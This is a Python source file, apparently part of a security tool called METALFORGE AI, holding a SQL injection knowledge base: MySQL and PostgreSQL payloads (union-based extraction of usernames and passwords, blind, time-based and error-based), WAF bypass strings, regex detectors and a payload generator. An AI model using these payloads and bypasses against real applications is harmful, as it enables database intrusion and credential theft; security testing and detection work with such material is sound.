# metalforge-ai/knowledge/sqli_patterns.py
# SQL Injection Knowledge Base for METALFORGE AI
# Stores SQL injection patterns and WAF bypass techniques for PHP applications.

import logging
import re
from typing import Dict, List
from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn

logger = logging.getLogger(__name__)

console = Console()

class SQLInjectionKnowledgeBase:
    def __init__(self):
        """Initialize the SQL injection knowledge base with patterns and bypasses."""
        self.patterns = {
            "mysql": [
                {
                    "type": "union_based",
                    "patterns": [
                        r"UNION\s+SELECT.*?\bFROM\b.*?--",
                        r"UNION\s+ALL\s+SELECT.*?\bFROM\b.*?#"
                    ],
                    "description": "Union-based SQL injection for data extraction",
                    "example_payloads": [
                        "1' UNION SELECT 1,username,password FROM users--",
                        "1 UNION ALL SELECT NULL,table_name FROM information_schema.tables--"
                    ]
                },
                {
                    "type": "boolean_blind",
                    "patterns": [
                        r"AND\s+IF\s*\(.*?\,.*?--",
                        r"AND\s*\(SELECT\s+IF\s*\(.*?\)\).*?--"
                    ],
                    "description": "Boolean-based blind SQL injection",
                    "example_payloads": [
                        "1' AND IF(1=1,1,0)--",
                        "1' AND (SELECT IF(LENGTH(database())>0,1,0))--"
                    ]
                },
                {
                    "type": "time_based",
                    "patterns": [
                        r"AND\s+IF\s*\(.*?\,SLEEP\s*\(.*?--",
                        r"AND\s+SLEEP\s*\(.*?--"
                    ],
                    "description": "Time-based blind SQL injection",
                    "example_payloads": [
                        "1' AND IF(1=1,SLEEP(5),0)--",
                        "1' AND SLEEP(5)--"
                    ]
                },
                {
                    "type": "error_based",
                    "patterns": [
                        r"AND\s+UPDATEXML\s*\(.*?\,CONCAT.*?\)--",
                        r"AND\s+EXTRACTVALUE\s*\(.*?\)--"
                    ],
                    "description": "Error-based SQL injection for data extraction",
                    "example_payloads": [
                        "1' AND UPDATEXML(1,CONCAT(0x2e,database()),1)--",
                        "1' AND EXTRACTVALUE(1,CONCAT(0x2e,version()))--"
                    ]
                }
            ],
            "postgresql": [
                {
                    "type": "union_based",
                    "patterns": [
                        r"UNION\s+SELECT.*?\bFROM\b.*?--"
                    ],
                    "description": "Union-based SQL injection for PostgreSQL",
                    "example_payloads": [
                        "1' UNION SELECT 1,usename,passwd FROM pg_user--"
                    ]
                }
            ]
        }
        self.waf_bypasses = [
            {"technique": "inline_comment", "value": "/*comment*/"},
            {"technique": "space_obfuscation", "value": "%20"},
            {"technique": "newline", "value": "%0a"},
            {"technique": "sqlmap_comment", "value": "/*!50000SELECT*/"}
        ]
        logger.info("SQL injection knowledge base initialized")

    def get_sqli_patterns(self, database: str = "mysql") -> List[Dict]:
        """
        Retrieve SQL injection patterns for the specified database.

        Args:
            database (str): Database type (e.g., 'mysql', 'postgresql').

        Returns:
            List[Dict]: List of SQL injection patterns.
        """
        logger.info(f"Retrieving SQLi patterns for {database}")
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task(f"Fetching SQLi patterns for {database}...", total=1)

                patterns = self.patterns.get(database.lower(), [])
                if not patterns:
                    logger.warning(f"No patterns found for database: {database}")
                progress.advance(task)

            logger.info(f"Retrieved {len(patterns)} SQLi patterns for {database}")
            return patterns
        except Exception as e:
            logger.error(f"Failed to retrieve SQLi patterns: {str(e)}")
            raise RuntimeError(f"SQLi pattern retrieval failed: {str(e)}")

    def get_waf_bypasses(self) -> List[Dict]:
        """
        Retrieve WAF bypass techniques for SQL injection.

        Returns:
            List[Dict]: List of WAF bypass techniques.
        """
        logger.info("Retrieving WAF bypass techniques")
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task("Fetching WAF bypasses...", total=1)
                bypasses = self.waf_bypasses.copy()
                progress.advance(task)

            logger.info(f"Retrieved {len(bypasses)} WAF bypass techniques")
            return bypasses
        except Exception as e:
            logger.error(f"Failed to retrieve WAF bypasses: {str(e)}")
            raise RuntimeError(f"WAF bypass retrieval failed: {str(e)}")

    def match_sqli_patterns(self, code_snippet: str, file_path: str, line_num: int, database: str = "mysql") -> List[Dict]:
        """
        Match SQL injection patterns against a code snippet.

        Args:
            code_snippet (str): Code snippet to analyze.
            file_path (str): Path to the file containing the snippet.
            line_num (int): Line number of the snippet.
            database (str): Database type (e.g., 'mysql').

        Returns:
            List[Dict]: List of matched SQL injection findings.
        """
        logger.info(f"Matching SQLi patterns in {file_path}:{line_num}")
        try:
            findings = []
            patterns = self.get_sqli_patterns(database)
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task("Matching SQLi patterns...", total=len(patterns))

                for pattern_group in patterns:
                    for pattern in pattern_group["patterns"]:
                        if re.search(pattern, code_snippet, re.IGNORECASE):
                            findings.append({
                                "type": f"SQL Injection ({pattern_group['type']})",
                                "severity": "Critical",
                                "confidence": 85,
                                "file": file_path,
                                "line": line_num,
                                "code_snippet": code_snippet[:200],
                                "description": pattern_group["description"],
                                "example_payload": pattern_group["example_payloads"][0]
                            })
                    progress.advance(task)

            logger.info(f"Found {len(findings)} SQLi pattern matches")
            return findings
        except Exception as e:
            logger.error(f"SQLi pattern matching failed: {str(e)}")
            raise RuntimeError(f"SQLi pattern matching failed: {str(e)}")

    def generate_sqli_payload(self, pattern_type: str, database: str = "mysql") -> List[str]:
        """
        Generate SQL injection payloads for a specific pattern type.

        Args:
            pattern_type (str): Type of SQLi pattern (e.g., 'union_based', 'time_based').
            database (str): Database type (e.g., 'mysql').

        Returns:
            List[str]: List of generated payloads.
        """
        logger.info(f"Generating SQLi payloads for {pattern_type} ({database})")
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task(f"Generating {pattern_type} payloads...", total=1)

                patterns = self.get_sqli_patterns(database)
                for pattern_group in patterns:
                    if pattern_group["type"] == pattern_type:
                        payloads = pattern_group["example_payloads"]
                        progress.advance(task)
                        logger.info(f"Generated {len(payloads)} {pattern_type} payloads")
                        return payloads

                logger.warning(f"No payloads found for {pattern_type}")
                progress.advance(task)
                return []
        except Exception as e:
            logger.error(f"SQLi payload generation failed: {str(e)}")
            raise RuntimeError(f"SQLi payload generation failed: {str(e)}")